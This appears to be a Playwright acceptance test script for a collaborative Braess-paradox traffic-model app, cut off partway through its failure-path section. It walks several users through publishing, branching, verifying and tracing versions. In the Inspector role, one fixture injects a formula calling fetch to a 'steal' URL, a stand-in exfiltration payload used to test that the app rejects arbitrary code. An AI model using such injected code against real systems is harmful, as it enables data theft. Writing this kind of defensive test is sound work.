// Browser acceptance run.
//   Alice publishes the traffic experiment → Bob challenges it and signs a finding → Carol takes over in a
//   blank environment and publishes generation 3 → Erin, a fourth blank session, traces all three generations;
//   the failure paths; Dave creates the Amdahl work from blank and Frank recomputes it in a clean environment;
//   the teacher's review desk re-runs a batch of student branches.
// Every role uses a brand-new Chrome user-data directory (an independent browser profile = a clean environment)
// and works through real clicks, downloads and file imports.
//
// Usage: node e2e/run.mjs [--update-samples] [--headed] [--channel=msedge] [--label=edge]
import { chromium } from 'playwright-core';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { createServer } from '../server.mjs';
import { readPackage, buildPackage } from '../public/core/pkg.js';
import { execute } from '../public/core/model.js';
import { makeChildVersion, makeRun, makeFinding, branchSpec } from '../public/core/records.js';
import { repack } from '../tests/helpers.mjs';

const ROOT = path.dirname(path.dirname(fileURLToPath(import.meta.url)));
const UPDATE_SAMPLES = process.argv.includes('--update-samples');
const HEADED = process.argv.includes('--headed');
const option = (name) => process.argv.find((a) => a.startsWith(`--${name}=`))?.split('=')[1] ?? null;
const WANTED_CHANNEL = option('channel');
const LABEL = option('label');
const SUFFIX = LABEL ? `-${LABEL}` : '';

const OUT = path.join(ROOT, 'acceptance', `artifacts${SUFFIX}`);
const SHOTS = path.join(OUT, 'screenshots');

const steps = [];
const pageErrors = [];
const ids = {};
const files = {};
let BASE = '';
let channel = 'chrome';
let profilesDir = '';

function record(role, step, expected, actual, pass) {
  steps.push({ role, step, expected: String(expected), actual: String(actual), pass: !!pass });
  console.log(`${pass ? 'PASS' : 'FAIL'} [${role}] ${step} | expected: ${expected} | actual: ${actual}`);
}
const eq = (role, step, expected, actual) => record(role, step, expected, actual, String(expected) === String(actual));
function has(role, step, needle, text) {
  const t = String(text ?? '').replace(/\s+/g, ' ');
  const i = t.indexOf(needle);
  record(role, step, `contains "${needle}"`, i >= 0 ? `found: "…${t.slice(Math.max(0, i - 25), i + needle.length + 35)}…"` : `not found. Actual text: ${t.slice(0, 200)}`, i >= 0);
}

async function openProfile(name) {
  const dir = path.join(profilesDir, name);
  const ctx = await chromium.launchPersistentContext(dir, {
    channel, headless: !HEADED, acceptDownloads: true, locale: 'en-US', viewport: { width: 1280, height: 900 },
  });
  const page = ctx.pages()[0] ?? (await ctx.newPage());
  page.setDefaultTimeout(20000);
  page.on('pageerror', (e) => pageErrors.push(`[${name}] ${e.message}`));
  page.on('console', (m) => { if (m.type() === 'error' && !/404/.test(m.text())) pageErrors.push(`[${name}] console: ${m.text()}`); });
  await page.goto(`${BASE}/#/`);
  await page.waitForSelector('[data-testid="new-blank"]');
  return { ctx, page, name };
}

async function goHome(page) {
  await page.goto('about:blank');
  await page.goto(`${BASE}/#/`);
  await page.waitForSelector('[data-testid="new-blank"]');
}
async function go(page, hash, selector) {
  await page.goto('about:blank');
  await page.goto(`${BASE}/${hash}`);
  await page.waitForSelector(selector);
}
async function expectBlank(role, page) {
  eq(role, 'Clean environment: the library is empty', 1, await page.locator('[data-testid="shelf-empty"]').count());
}
async function setName(page, name) {
  await page.click('[data-testid="identity"]');
  await page.fill('[data-testid="ask-input"]', name);
  await page.click('[data-testid="ask-ok"]');
  await page.waitForSelector(`#identity[data-name="${name}"]`);
}
async function importFile(page, file) {
  await goHome(page);
  await page.setInputFiles('[data-testid="import-file"]', file);
  const panel = page.locator('[data-testid="import-result"]').last();
  await panel.waitFor();
  return { status: await panel.getAttribute('data-status'), text: await panel.innerText() };
}
async function openImported(page) {
  await page.click('[data-testid="open-imported"]');
  await page.waitForSelector('[data-testid="version-id"]');
}
const versionId = async (page) => (await page.textContent('[data-testid="version-id"]')).trim();
const text = async (page, sel) => (await page.locator(sel).first().innerText()).replace(/\s+/g, ' ').trim();
const outRaw = (page, name) => page.getAttribute(`[data-testid="out-${name}"]`, 'data-raw');

async function recompute(page, values, captionNeedle) {
  for (const [name, value] of Object.entries(values)) await page.fill(`[data-testid="input-${name}"]`, String(value));
  await page.click('[data-testid="recompute"]');
  if (captionNeedle) {
    await page.waitForFunction((t) => {
      const cap = document.querySelector('[data-testid="results-table"] caption');
      return cap && cap.textContent.includes(t) && !document.querySelector('.results.stale');
    }, captionNeedle);
  }
}
async function waitVerdict(page, claimId, needle) {
  await page.waitForFunction(([id, t]) => document.querySelector(`[data-testid="verdict-${id}"]`)?.textContent.includes(t), [claimId, needle]);
}
const verdictCode = (page, id) => page.getAttribute(`[data-testid="judgment-${id}"]`, 'data-code');
const waitGeneration = (page, n) => page.waitForFunction((g) => document.querySelector('[data-testid="version-generation"]')?.textContent.trim() === `Generation ${g}`, n);

async function exportHere(page, role, folder) {
  const [download] = await Promise.all([page.waitForEvent('download'), page.click('[data-testid="export"]')]);
  const name = download.suggestedFilename();
  const dir = path.join(OUT, folder);
  await fs.mkdir(dir, { recursive: true });
  const dest = path.join(dir, name);
  await download.saveAs(dest);
  await page.waitForSelector('[data-testid="export-panel"]');
  eq(role, 'Share: the file name shown on screen is the name of the downloaded file', name, (await page.textContent('[data-testid="export-file"]')).trim());
  has(role, 'Share: the screen tells the recipient how to open the file', 'click "Import a work file" and choose this file', await text(page, '[data-testid="export-panel"]'));
  return dest;
}

async function verifyHere(page) {
  const before = await page.evaluate(() => document.querySelector('[data-testid="verify-panel"]')?.dataset.record ?? '');
  await page.click('[data-testid="verify"]');
  await page.waitForFunction((prev) => { const p = document.querySelector('[data-testid="verify-panel"]'); return p && p.dataset.record && p.dataset.record !== prev; }, before);
  const panel = page.locator('[data-testid="verify-panel"]');
  const status = await panel.getAttribute('data-status');
  const headline = (await page.textContent('[data-testid="verify-headline"]')).trim().replace('Independent re-run: ', '');
  const rows = await page.$$eval('[data-testid="verify-panel"] tbody tr[data-output]', (trs) => trs.map((tr) => ({
    target: tr.dataset.target, id: tr.dataset.targetId, output: tr.dataset.output, pass: tr.dataset.pass,
    rec: tr.querySelector('.rec').textContent, mine: tr.querySelector('.mine').textContent, tol: tr.querySelector('.tol').textContent,
  })));
  return { status, headline, rows, panelText: await text(page, '[data-testid="verify-panel"]') };
}
const row = (v, id, output) => v.rows.find((r) => r.id === id && r.output === output) ?? {};
const shot = (page, name) => page.screenshot({ path: path.join(SHOTS, `${name}.png`), fullPage: true });
const view = async (page, name, selector) => {
  if (selector) await page.locator(selector).first().scrollIntoViewIfNeeded();
  await page.screenshot({ path: path.join(SHOTS, `${name}.png`) });
};

// ============================================================================
// Alice publishes the traffic experiment
// ============================================================================
async function roleAlice() {
  const R = 'Alice (first author)';
  let { ctx, page } = await openProfile('alice');
  await expectBlank(R, page);
  await setName(page, 'Alice');
  await page.click('[data-testid="new-template"]');
  if (UPDATE_SAMPLES) {
    // Only the author needs the separately held original when issuing the bundled edition.
    const chapter = path.join(ROOT, 'papers', 'local', 'networks-book-ch08.pdf');
    await fs.access(chapter);
    await page.setInputFiles('[data-testid="studio-paper-file"]', chapter);
    await page.waitForSelector('[data-testid="check-quotes"]:enabled');
    await page.click('[data-testid="check-quotes"]');
    await page.waitForSelector('[data-testid="quote-check"][data-found="4"][data-total="4"]');
  }
  await page.waitForSelector('[data-testid="no-errors"]');
  await page.click('[data-testid="run-baseline"]');
  await page.waitForSelector('[data-testid="baseline-check"]');
  eq(R, 'Studio: the baseline and the 4 checkpoints reproduce on this machine', 'consistent', await page.getAttribute('[data-testid="baseline-check"]', 'data-status'));
  await page.fill('[data-field="meta.contribution"]', 'Created the traffic experiment from the network in Chapter 8 of the textbook; registered sources, assumptions, formulas and four teaching-variant checkpoints; published generation 1.');
  await page.click('[data-testid="publish-version"]');
  await page.waitForSelector('[data-testid="version-id"]');
  ids.v1 = await versionId(page);
  record(R, 'Publish: a stable version id is produced', 'lpv- plus 16 hex digits', ids.v1, /^lpv-[0-9a-f]{16}$/.test(ids.v1));
  eq(R, 'The release is generation 1', 'Generation 1', (await page.textContent('[data-testid="version-generation"]')).trim());

  // first open: the question and the shortcut that is not open yet
  has(R, 'First screen: the opening question', 'If you could build this road for free, would everyone get home faster?', await text(page, '[data-testid="question"]'));
  eq(R, 'First screen: the shortcut is not open yet (one network, and a question mark for the other)', 1, await page.locator('[data-testid="net-after-hidden"]').count());
  await view(page, '01-alice-first-screen-guess');
  await page.click('[data-testid="guess-0"]');
  await page.waitForSelector('[data-testid="guess-feedback"]');
  await page.waitForSelector('[data-testid="net-after"]');
  eq(R, 'Baseline N=4000: T_old', '65', await outRaw(page, 'T_old'));
  eq(R, 'Baseline N=4000: T_new', '80', await outRaw(page, 'T_new'));
  eq(R, 'Baseline N=4000: delta', '15', await outRaw(page, 'delta'));
  has(R, 'Guess feedback: the reader guessed "get home sooner", the computed answer is later', 'This machine computed: "get home later"', await text(page, '[data-testid="guess-feedback"]'));
  has(R, 'Network picture: names the route traffic moved to and the congested roads', 'The congestion is on A→C and D→B', await text(page, '[data-testid="net-after"]'));
  await waitVerdict(page, 'C2', 'N = 4000');
  eq(R, 'Verdict C2 (textbook instance): reproduced as stated', 'reproduced', await verdictCode(page, 'C2'));
  eq(R, 'Verdict C1 (Braess, existence): this point is a witness', 'witness', await verdictCode(page, 'C1'));
  await view(page, '02-alice-baseline-65-80', '[data-testid="net-after"]');

  // from the release to the textbook locator and the actual expression
  has(R, 'Evidence: where to find claim C2 in the source', 'Caption of Figure 8.2, p. 232', await text(page, '[data-testid="locator-C2"]'));
  has(R, 'Evidence: the source wording saved with the version for C2', 'the travel time at equilibrium is now 80 minutes', await text(page, '[data-testid="quote-C2"]'));
  has(R, 'Evidence: page numbers of source S2', 'Figure 8.1 (p. 230) and Figure 8.2 (p. 232)', await text(page, '[data-testid="source-S2"]'));
  has(R, 'Evidence: source S1 is marked as original research', 'Original research', await text(page, '[data-testid="source-S1"]'));
  has(R, 'Evidence: source S3 is marked as a teaching variant', 'Teaching variant', await text(page, '[data-testid="source-S3"]'));
  await page.click('[data-testid="results-table"] tr[data-output="T_new"] button');
  await page.waitForSelector('[id="formula-T_new"].flash');
  const fT = await text(page, '[data-testid="formula-T_new"]');
  has(R, 'Formula: normalised definition of T_new', 'T_new = c_new + 0 + c_new', fT);
  has(R, 'Formula: the values actually substituted for T_new in this run', '40 + 0 + 40', fT);
  has(R, 'Formula: the assumption ids T_new relies on', 'A1', fT);
  await view(page, '03-alice-formulas-and-substitution', '[data-testid="formulas-table"]');
  await shot(page, '04-alice-full-page');

  // the whole exploration also works from the keyboard
  await page.focus('[data-testid="slider-N"]');
  await page.keyboard.press('ArrowLeft');
  eq(R, 'Keyboard: one Left-arrow press on the slider moves N down by one step', '3900', await page.inputValue('[data-testid="input-N"]'));
  await page.focus('[data-testid="input-N"]');
  await page.keyboard.press('Enter');
  await page.waitForFunction(() => document.querySelector('[data-testid="results-table"] caption')?.textContent.includes('N = 3900') && !document.querySelector('.results.stale'));
  eq(R, 'Keyboard: Enter in the value box recomputes (N=3900): T_old / T_new', '64.5 / 78', `${await outRaw(page, 'T_old')} / ${await outRaw(page, 'T_new')}`);
  has(R, 'The result table carries units', 'min', await text(page, '[data-testid="results-table"] tr[data-output="T_new"]'));
  await page.fill('[data-testid="input-N"]', '4000');
  await page.keyboard.press('Enter');
  await page.waitForFunction(() => document.querySelector('[data-testid="results-table"] caption')?.textContent.includes('N = 4000') && !document.querySelector('.results.stale'));

  files.A = await exportHere(page, R, 'alice');

  // drafts are editable, releases are read-only: a revision creates a new generation and the parent stays the same
  await page.click('[data-testid="revise"]');
  await page.waitForSelector('[data-field="challenge.prompt"]');
  await page.fill('[data-field="challenge.prompt"]', '(Revised) Can you find a traffic volume where the shortcut really helps everyone? Then think about why.');
  await page.waitForSelector('[data-testid="no-errors"]');
  await page.click('[data-testid="run-baseline"]');
  await page.waitForSelector('[data-testid="baseline-check"][data-status="consistent"]');
  await page.fill('[data-field="meta.changeNote"]', 'Only the wording of the challenge changed.');
  await page.click('[data-testid="publish-version"]');
  await waitGeneration(page, 2);
  ids.v1b = await versionId(page);
  record(R, 'Revision: a new version id is produced (different from generation 1)', `not ${ids.v1}`, ids.v1b, ids.v1b !== ids.v1);
  has(R, 'Revision: the new version shows what changed and its parent', 'challenge changed', await text(page, '[data-testid="branch-card"]'));
  await go(page, `#/v/${ids.v1}`, '[data-testid="challenge"]');
  has(R, 'Read-only: the challenge of generation 1 is unchanged', 'Can you find a traffic volume where the shortcut really does help everyone?', await text(page, '[data-testid="challenge"]'));

  // close the browser, open it again, and enter from the work
  await ctx.close();
  ({ ctx, page } = await openProfile('alice'));
  eq(R, 'After closing and reopening the browser: the library still lists generation 1', 1, await page.locator(`[data-testid="open-${ids.v1}"]`).count());
  await page.click(`[data-testid="open-${ids.v1}"]`);
  await page.waitForSelector('[data-testid="version-id"]');
  eq(R, 'After reopening: it is the same version', ids.v1, await versionId(page));
  eq(R, 'After reopening: T_old is still 65', '65', await outRaw(page, 'T_old'));
  eq(R, 'After reopening: T_new is still 80', '80', await outRaw(page, 'T_new'));
  const runCount = await page.locator('[data-testid="runs-table"] tbody tr').count();
  record(R, 'After reopening: the earlier run records are still there', 'at least 1', runCount, runCount >= 1);
  await ctx.close();
}

// ============================================================================
// Bob challenges the work and signs what he found
// ============================================================================
async function roleBob() {
  const R = 'Bob (challenger)';
  const { ctx, page } = await openProfile('bob');
  await expectBlank(R, page);
  await setName(page, 'Bob');
  const imp = await importFile(page, files.A);
  eq(R, "Import Alice's file: passes the content check", 'ok', imp.status);
  await openImported(page);
  eq(R, "After importing: the work opened is Alice's generation 1", ids.v1, await versionId(page));
  await page.click('[data-testid="guess-skip"]');
  await page.waitForSelector('[data-testid="net-after"]');
  await recompute(page, { N: 2000 }, 'N = 2000');
  eq(R, 'N=2000: T_old', '55', await outRaw(page, 'T_old'));
  eq(R, 'N=2000: T_new', '40', await outRaw(page, 'T_new'));
  eq(R, 'N=2000: delta', '-15', await outRaw(page, 'delta'));
  await waitVerdict(page, 'C2', 'N = 2000');
  eq(R, 'Verdict C2 (textbook instance): conditions changed, direction reversed (not a refutation of the textbook)', 'changed-reversed', await verdictCode(page, 'C2'));
  const c2 = await text(page, '[data-testid="verdict-C2"]');
  has(R, 'Wording for C2: this run does not test the textbook sentence', 'This run does not test this sentence', c2);
  has(R, 'Wording for C2: the direction reverses relative to the textbook baseline', 'reverses the direction', c2);
  eq(R, 'Verdict C1 (existence): does not hold here, which is not a refutation', 'not-here', await verdictCode(page, 'C1'));

  // a separate, signed universal conjecture
  await page.click('[data-testid="conj-details"] summary');
  await page.fill('[data-testid="conj-text"]', 'Across the whole adjustable domain of this model, adding the road always makes everyone strictly slower.');
  await page.selectOption('[data-testid="conj-quantifier"]', 'forall');
  await page.fill('[data-testid="conj-predicate"]', 'delta > 0');
  await page.click('[data-testid="conj-add"]');
  await page.waitForSelector('[data-testid="judgment-C3"]');
  eq(R, "Verdict C3 (Bob's new universal conjecture): N=2000 is a counterexample in the domain", 'counterexample', await verdictCode(page, 'C3'));
  has(R, 'Wording for C3', 'Counterexample in the domain', await text(page, '[data-testid="verdict-C3"]'));
  await view(page, '05-bob-n2000-verdicts-aim-at-claims', '[data-testid="judgment-C1"]');

  await page.fill('[data-testid="pub-statement"]', 'With traffic down to 2000 the shortcut really does help everyone; "adding a road always makes it slower" fails here.');
  await page.fill('[data-testid="pub-explanation"]', 'With few cars both congestible roads are nearly empty, so the shortcut lets everyone skip one 45-minute fixed road.');
  has(R, 'The generated observation states the claim, the conditions and what was observed', 'at N = 2000 cars, observed T_old = 55 min, T_new = 40 min, delta = −15 min', await text(page, '[data-testid="pub-observation"]'));
  await page.click('[data-testid="publish-finding"]');
  await waitGeneration(page, 2);
  ids.v2 = await versionId(page);
  record(R, 'Publish: a generation 2 version id is produced', 'lpv-… (different from generation 1)', ids.v2, /^lpv-[0-9a-f]{16}$/.test(ids.v2) && ids.v2 !== ids.v1);
  const branch = await text(page, '[data-testid="branch-card"]');
  has(R, "Generation 2 opens with Bob's question", 'With traffic down to 2000 the shortcut really does help everyone', branch);
  has(R, 'Generation 2 opens with the conditions he changed', 'Changed Total traffic (N) from 4000 to 2000 cars', branch);
  has(R, 'Generation 2 opens with the parent work', 'generation 1 · Alice', branch);
  has(R, "Generation 2: the explanation is marked as the author's conjecture", "author's conjecture", branch);
  await view(page, '06-bob-generation-2-branch');

  // the finding is still there after a refresh
  await page.reload();
  await page.waitForSelector('[data-testid="finding"]');
  has(R, 'After a refresh: the finding is still there, with its observation', 'at N = 2000 cars, observed', await text(page, '[data-testid="finding"]'));
  await page.click('[data-testid="finding"] details summary');
  const judg = await text(page, '[data-testid="finding"] details');
  has(R, 'Saved finding: the wording for the textbook example', 'Conditions changed · direction reversed', judg);
  has(R, 'Saved finding: the wording for the universal conjecture', 'Counterexample in the domain', judg);

  // the parent version still says 4000
  await go(page, `#/lineage/${ids.v2}`, '[data-testid="lineage"]');
  has(R, 'Lineage: the parent (generation 1) still has the baseline 4000', 'N = 4000', await text(page, '[data-testid="gen-baseline-1"]'));
  has(R, 'Lineage: generation 2 has the baseline 2000', 'N = 2000', await text(page, '[data-testid="gen-baseline-2"]'));
  await go(page, `#/diff/${ids.v1}/${ids.v2}`, '[data-testid="diff-table"]');
  const diff = await text(page, '[data-testid="diff-table"]');
  has(R, 'Compare two versions: parameters', 'N (Total traffic): 4000 → 2000 cars', diff);
  has(R, 'Compare two versions: the reach of the claims (C3 added as a reader conjecture)', 'Added claim C3 (For all inputs in the domain; Reader conjecture; Bob)', diff);
  has(R, 'Compare two versions: the program did not change', 'Formulas and program unchanged', diff);
  has(R, 'Compare two versions: the assumptions did not change', 'Assumptions unchanged', diff);
  await view(page, '07-bob-compare-two-versions');

  // changing only the display name cannot rewrite an earlier byline
  await setName(page, 'Bob renamed');
  await go(page, `#/v/${ids.v2}`, '[data-testid="publisher-name"]');
  eq(R, 'After changing the display name: the byline of generation 2 is unchanged', 'Bob', await text(page, '[data-testid="publisher-name"]'));
  await setName(page, 'Bob');

  files.B = await exportHere(page, R, 'bob');
  await ctx.close();
}

// ============================================================================
// Carol takes over in a blank environment with nothing but Bob's file
// ============================================================================
async function roleCarol() {
  const R = 'Carol (third person, blank environment)';
  const { ctx, page } = await openProfile('carol');
  await expectBlank(R, page);
  await setName(page, 'Carol');
  const imp = await importFile(page, files.B);
  eq(R, "Import only Bob's file: passes the content check", 'ok', imp.status);
  has(R, 'Import report: both bylines are read from the file', 'generation 1 Alice → generation 2 Bob', imp.text);
  await openImported(page);
  eq(R, "The work opened is Bob's generation 2", ids.v2, await versionId(page));
  const branch = await text(page, '[data-testid="branch-card"]');
  has(R, "First thing shown: Bob's question", 'With traffic down to 2000 the shortcut really does help everyone', branch);
  has(R, 'First thing shown: the conditions he changed', 'Changed Total traffic (N) from 4000 to 2000 cars', branch);
  has(R, "First thing shown: the parent work (Alice's generation 1)", 'generation 1 · Alice', branch);
  has(R, "Bob's result is labelled as the publisher's record", "publisher's record", branch);
  has(R, 'Origin note: not verified on this machine yet', 'have not been verified on this machine yet', await text(page, '[data-testid="origin"]'));
  const credits = await text(page, '[data-testid="credits"]');
  has(R, 'Bylines: the original paper author', 'Original paper author Dietrich Braess', credits);
  has(R, 'Bylines: the work author Alice', 'Work author Alice (self-declared)', credits);
  has(R, 'Bylines: the branch author Bob and what he did', 'Branch author Bob (self-declared) Changed Total traffic (N) from 4000 to 2000 cars', credits);

  await page.click('[data-testid="add-evidence"]');
  has(R, "Bob's explanation is marked as a conjecture and keeps an entry point for adding evidence later", 'This finding supplies evidence for the explanation of', await text(page, '[id="publish"]'));
  await page.click('[id="publish"] .alert.info button');
  eq(R, 'The evidence link can be removed again before publishing', 0, await page.locator('[id="publish"] .alert.info').count());

  const v = await verifyHere(page);
  eq(R, 'Independent re-run of generation 2: overall status', 'consistent', v.status);
  eq(R, "Independent re-run: baseline T_old, publisher's record", '55', row(v, 'baseline', 'T_old').rec);
  eq(R, 'Independent re-run: baseline T_old, computed here just now', '55', row(v, 'baseline', 'T_old').mine);
  eq(R, "Independent re-run: baseline T_new, publisher's record", '40', row(v, 'baseline', 'T_new').rec);
  eq(R, 'Independent re-run: baseline T_new, computed here just now', '40', row(v, 'baseline', 'T_new').mine);
  eq(R, 'Independent re-run: the registered tolerance', '1e-9', row(v, 'baseline', 'T_new').tol);
  await view(page, '08-carol-independent-re-run', '[data-testid="verify-panel"]');

  await page.click('[data-testid="branch-continue"]');
  await recompute(page, { N: 3000 }, 'N = 3000');
  eq(R, 'N=3000: T_old', '60', await outRaw(page, 'T_old'));
  eq(R, 'N=3000: T_new', '60', await outRaw(page, 'T_new'));
  eq(R, 'N=3000: delta', '0', await outRaw(page, 'delta'));
  await waitVerdict(page, 'C2', 'N = 3000');
  eq(R, 'Verdict C2: conditions changed, exact tie', 'changed-tie', await verdictCode(page, 'C2'));
  eq(R, "Verdict C3 (Bob's universal conjecture): a tie is a counterexample too", 'counterexample', await verdictCode(page, 'C3'));

  // to speak about the turning point on the whole domain, attach a full enumeration
  await page.click('[data-testid="enumerate"]');
  await page.waitForSelector('[data-testid="enum-summary"]');
  const en = await text(page, '[data-testid="enum-summary"]');
  has(R, 'Full enumeration: 40 points', '40 points', en);
  has(R, 'Full enumeration: below 3000 the road helps', 'N = 100…2900: the new road makes everyone faster (29 points)', en);
  has(R, 'Full enumeration: a tie at 3000', 'N = 3000: exact tie (1 point)', en);
  has(R, 'Full enumeration: above 3000 the road hurts', 'N = 3100…4000: the new road makes everyone slower (10 points)', en);
  await view(page, '09-carol-curve-and-enumeration', '[id="curve"]');
  await page.check('[data-testid="pub-type-domain"]');
  await page.fill('[data-testid="pub-statement"]', 'I found the point where the shortcut turns from helpful to harmful: at N = 3000 it is an exact tie.');
  has(R, 'The observation for a domain-wide conclusion carries the full enumeration', 'Full enumeration of the domain', await text(page, '[data-testid="pub-observation"]'));
  await page.click('[data-testid="publish-finding"]');
  await waitGeneration(page, 3);
  ids.v3 = await versionId(page);
  record(R, 'Signed and published generation 3', 'lpv-… (different from both earlier generations)', ids.v3, /^lpv-[0-9a-f]{16}$/.test(ids.v3) && ![ids.v1, ids.v2].includes(ids.v3));
  eq(R, 'Byline of generation 3', 'Carol', await text(page, '[data-testid="publisher-name"]'));
  has(R, 'Lineage of generation 3: three bylines', 'Gen 1 · Alice → Gen 2 · Bob → Gen 3 · Carol', await text(page, '[data-testid="lineage-chips"]'));
  await view(page, '10-carol-generation-3');
  files.C = await exportHere(page, R, 'carol');
  await ctx.close();
}

// ============================================================================
// Erin: generation 3 imported into another blank session; all three generations can be traced
// ============================================================================
async function roleErin() {
  const R = 'Erin (fourth blank session)';
  const { ctx, page } = await openProfile('erin');
  await expectBlank(R, page);
  await setName(page, 'Erin');
  const imp = await importFile(page, files.C);
  eq(R, "Import Carol's file: passes the content check", 'ok', imp.status);
  has(R, 'Import report: three bylines', 'generation 1 Alice → generation 2 Bob → generation 3 Carol', imp.text);
  await openImported(page);
  eq(R, "The work opened is Carol's generation 3", ids.v3, await versionId(page));
  await go(page, `#/lineage/${ids.v3}`, '[data-testid="lineage"]');
  for (const [gen, name, id, base] of [[1, 'Alice', ids.v1, 'N = 4000'], [2, 'Bob', ids.v2, 'N = 2000'], [3, 'Carol', ids.v3, 'N = 3000']]) {
    eq(R, `Lineage, generation ${gen}: byline`, name, await text(page, `[data-testid="gen-name-${gen}"]`));
    eq(R, `Lineage, generation ${gen}: the version id equals the id at the publishing end`, id, await text(page, `[data-testid="gen-id-${gen}"]`));
    has(R, `Lineage, generation ${gen}: baseline conditions`, base, await text(page, `[data-testid="gen-baseline-${gen}"]`));
  }
  await view(page, '11-erin-three-generation-lineage');
  await go(page, `#/v/${ids.v3}`, '[data-testid="credits"]');
  const credits = await text(page, '[data-testid="credits"]');
  has(R, "Bylines: Alice's contribution can be read", 'Work author Alice (self-declared) Created the traffic experiment from the network in Chapter 8', credits);
  has(R, "Bylines: Bob's contribution can be read", 'Branch author Bob (self-declared) Changed Total traffic (N) from 4000 to 2000 cars', credits);
  has(R, "Bylines: Carol's contribution can be read", 'Branch author Carol (self-declared) Changed Total traffic (N) from 2000 to 3000 cars', credits);
  has(R, "Bylines: Carol's verification of generation 2 came with the file", 'Verifier Carol (self-declared) Re-ran generation 2 independently: Re-run consistent', credits);
  const v = await verifyHere(page);
  eq(R, 'Independent re-run of generation 3: overall status', 'consistent', v.status);
  eq(R, 'Independent re-run of generation 3: baseline T_old, record / recomputed', '60/60', `${row(v, 'baseline', 'T_old').rec}/${row(v, 'baseline', 'T_old').mine}`);
  eq(R, 'Independent re-run of generation 3: baseline T_new, record / recomputed', '60/60', `${row(v, 'baseline', 'T_new').rec}/${row(v, 'baseline', 'T_new').mine}`);
  await go(page, `#/v/${ids.v2}`, '[data-testid="verify"]');
  const v2 = await verifyHere(page);
  eq(R, "Independent re-run of generation 2 (with Carol's full enumeration made on it): overall status", 'consistent', v2.status);
  has(R, "Carol's 40 enumeration points on generation 2 are recomputed one by one", '40 in total, 40 match, 0 do not', v2.panelText);
  await go(page, `#/v/${ids.v1}`, '[data-testid="verify"]');
  const v1 = await verifyHere(page);
  eq(R, "Independent re-run of generation 1 (with the earlier runs Bob left on it): overall status", 'consistent', v1.status);
  const earlier = new Set(v1.rows.filter((r) => r.target === 'run').map((r) => r.id)).size;
  record(R, 'Generation 1: the earlier runs that came with the file are recomputed one by one', 'at least 1 earlier run', `${earlier} earlier runs`, earlier >= 1);

  // a question on its own can be published, marked as untested
  await go(page, `#/v/${ids.v3}`, '[data-testid="pub-type-question"]');
  await page.check('[data-testid="pub-type-question"]');
  await page.fill('[data-testid="pub-statement"]', 'Would the turning point move if the fixed roads took 50 minutes instead of 45?');
  has(R, 'A question without a run is described as untested', 'It is untested', await text(page, '[data-testid="pub-observation"]'));
  await page.click('[data-testid="publish-finding"]');
  await waitGeneration(page, 4);
  ids.v4 = await versionId(page);
  const q = await text(page, '[data-testid="branch-card"]');
  has(R, 'Generation 4 is a question-only branch', 'Untested question', q);
  has(R, 'Generation 4 keeps the conditions of its parent', "Kept the parent's conditions (N = 3000 cars)", q);
  has(R, 'Generation 4: the lineage now has four bylines', 'Gen 3 · Carol → Gen 4 · Erin', await text(page, '[data-testid="lineage-chips"]'));
  await ctx.close();
}

// ============================================================================
// Inputs and records that would mislead a reader
// ============================================================================
async function roleInspector() {
  const R = 'Inspector (failure paths)';
  const textA = await fs.readFile(files.A, 'utf8');
  const pkgA = JSON.parse(textA);
  const dir = path.join(OUT, 'failure-samples');
  await fs.mkdir(dir, { recursive: true });
  const damaged = path.join(dir, 'damaged-snapshot.lpaper.json');
  const damagedText = textA.replace('"baseline": 4000', '"baseline": 4100');
  if (damagedText === textA) throw new Error('could not create the damaged sample');
  await fs.writeFile(damaged, damagedText);
  const future = path.join(dir, 'unknown-runner-version.lpaper.json');
  await fs.writeFile(future, JSON.stringify(await repack(pkgA, (rec) => { rec.body.spec.runner = { language: 'lp-expr', version: 99 }; }), null, 1));
  const wrong = path.join(dir, 'wrong-recorded-result.lpaper.json');
  await fs.writeFile(wrong, JSON.stringify(await repack(pkgA, (rec) => { rec.body.spec.baseline.expected.T_new = 70; rec.body.spec.baseline.expectedText.T_new = '70'; }), null, 1));
  const evil = path.join(dir, 'formula-with-arbitrary-code.lpaper.json');
  await fs.writeFile(evil, JSON.stringify(await repack(pkgA, (rec) => { rec.body.spec.outputs[0].expr = 'fetch("https://example.com/steal")'; }), null, 1));
  files.fixtures = { damaged, future, wrong, evil };

  const { ctx, page } = await openProfile('inspector');
  await expectBlank(R, page);
  await setName(page, 'Inspector');

  // 1. the input 8000
  await importFile(page, files.A);
  await openImported(page);
  await page.click('[data-testid="guess-skip"]');
  await page.waitForSelector('[data-testid="net-after"]');
  await page.fill('[data-testid="input-N"]', '8000');
  await page.click('[data-testid="recompute"]');
  await page.waitForSelector('[data-testid="domain-error"]');
  const dom = await text(page, '[data-testid="domain-error"]');
  has(R, 'Input 8000: says it is outside the domain', 'N = 8000 is outside the domain', dom);
  has(R, 'Input 8000: shows the allowed range', '100, 200, …, 4000 cars (step 100, 40 values)', dom);
  eq(R, 'Input 8000: no result value is shown', 0, await page.locator('[data-testid="out-T_new"]').count());
  await waitVerdict(page, 'C2', 'no verdict is given');
  eq(R, 'Input 8000: no verdict for C2', 'out-of-domain', await verdictCode(page, 'C2'));
  eq(R, 'Input 8000: no verdict for C1', 'out-of-domain', await verdictCode(page, 'C1'));
  has(R, 'Input 8000: the refused attempt is kept as a run record', 'N = 8000 is outside the domain', await text(page, '[data-testid="runs-table"] tr[data-status="out-of-domain"]'));
  await view(page, '12-failure-input-8000', '[data-testid="domain-error"]');

  // 2. a damaged snapshot
  const d = await importFile(page, damaged);
  eq(R, 'Damaged snapshot: import status', 'integrity-failed', d.status);
  has(R, 'Damaged snapshot: gives the reason', 'the content does not match its digest', d.text);
  has(R, 'Damaged snapshot: nothing is imported', 'Nothing was imported', d.text);
  eq(R, 'Damaged snapshot: no extra work appears in the library', 1, await page.locator('[data-testid="work"]').count());
  await view(page, '13-failure-damaged-snapshot', '[data-testid="import-result"]');

  // 3. an unknown runner version
  const f = await importFile(page, future);
  eq(R, 'Unknown runner version: the file is self-consistent and can be imported for reading', 'ok', f.status);
  has(R, 'Unknown runner version: the import already says it cannot run', 'runner lp-expr v99 is not supported', f.text);
  await openImported(page);
  has(R, 'Unknown runner version: the note at the top of the page', 'cannot be run or verified on this machine', await text(page, '[data-testid="not-runnable-banner"]'));
  const fv = await verifyHere(page);
  eq(R, 'Unknown runner version: status of the independent re-run', 'unsupported-runner', fv.status);
  eq(R, 'Unknown runner version: headline of the re-run', 'Unsupported runner version', fv.headline);
  eq(R, 'Unknown runner version: no value was computed', 0, fv.rows.length);

  // 4. a well-formed file whose earlier result was recorded wrongly on purpose
